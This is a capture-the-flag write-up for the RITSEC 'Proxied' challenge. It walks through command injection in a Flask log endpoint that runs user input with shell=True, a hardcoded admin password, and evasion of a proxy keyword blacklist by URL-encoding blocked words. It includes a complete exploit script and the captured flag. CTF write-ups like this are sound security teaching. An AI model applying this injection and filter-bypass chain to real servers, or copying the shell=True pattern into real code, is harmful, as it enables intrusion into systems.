# Proxied writeup - RITSEC CTF

this was a fun challenge combining a custom proxy with a vulnerable python flask app. we get `webserver.py` and `proxy` to reverse.

here's how to pop a shell and get the flag from a fresh setup. 

if you look at `webserver.py`, the `/admin/readlog` endpoint acts like this:
```python
return check_output(f'grep "{request.form["filter"]}" log.txt | tail -n 100', shell=True)
```
it passes whatever we put in `filter` straight to `shell=True`. classic command injection. sending `"; cat flag.txt ;"` as the filter string would let us read the flag.

the catch is we need a login token to hit that endpoint. to login, we hit `/login` with `username=admin` and `password=t0p5ecr3tp@ss` (hardcoded in the script). 
however, the webserver is restrictive and only accepts GET requests... but it parses `request.form`. flask doesn't actually care if it's a GET or POST, it just checks if the header `Content-Type: application/x-www-form-urlencoded` is there and parses the body anyway. so we just send a GET request *with* a body containing our login details, and it logs us in!

the last hurdle is the proxy itself in front of the webserver. running `strings proxy` shows it blacklists requests containing specific words: `username`, `admin`, `password`, `filter`, and `flag.txt`. 

the proxy just checks the raw byte buffer and doesn't bother to URL-decode the incoming request body before doing its checks. flask, however, *will* decode the url-encoded body when parsing form data! so we can literally just encode the first letter of our payloads to snake right past the proxy.
instead of sending `admin`, we send `%61dmin`. instead of `filter`, we send `%66ilter`.

here is the full python script to string it all together. just save this as `solve.py` and run it against the target:

```python
import requests
import warnings

# ignore the invalid cert warnings 
warnings.filterwarnings('ignore')

URL = "https://proxied.ctf.ritsec.club"
headers = {"Content-Type": "application/x-www-form-urlencoded"}

print("[*] Logging in as admin...")
# GET request with form body to bypass flask restrictions
login = "%75sername=%61dmin&%70assword=%740p5ecr3tp@ss"
res = requests.get(f"{URL}/login", data=login, headers=headers, verify=False)
token = res.text.strip()
print(f"[+] Got token: {token}")

print("[*] Sending exploit...")
# inject our payload, making sure to encode 'filter' and 'flag.txt' so the proxy ignores them
exploit = f'%75sername=%61dmin&token={token}&%66ilter="; cat fl%61g.txt ;"'
res = requests.get(f"{URL}/admin/readlog", data=exploit, headers=headers, verify=False)

print("\n[!] Flag output:")
print(res.text.strip())
```

run it:
```bash
python3 solve.py
```
output:
`RS{BY0_smugg1e_exp1oit}`
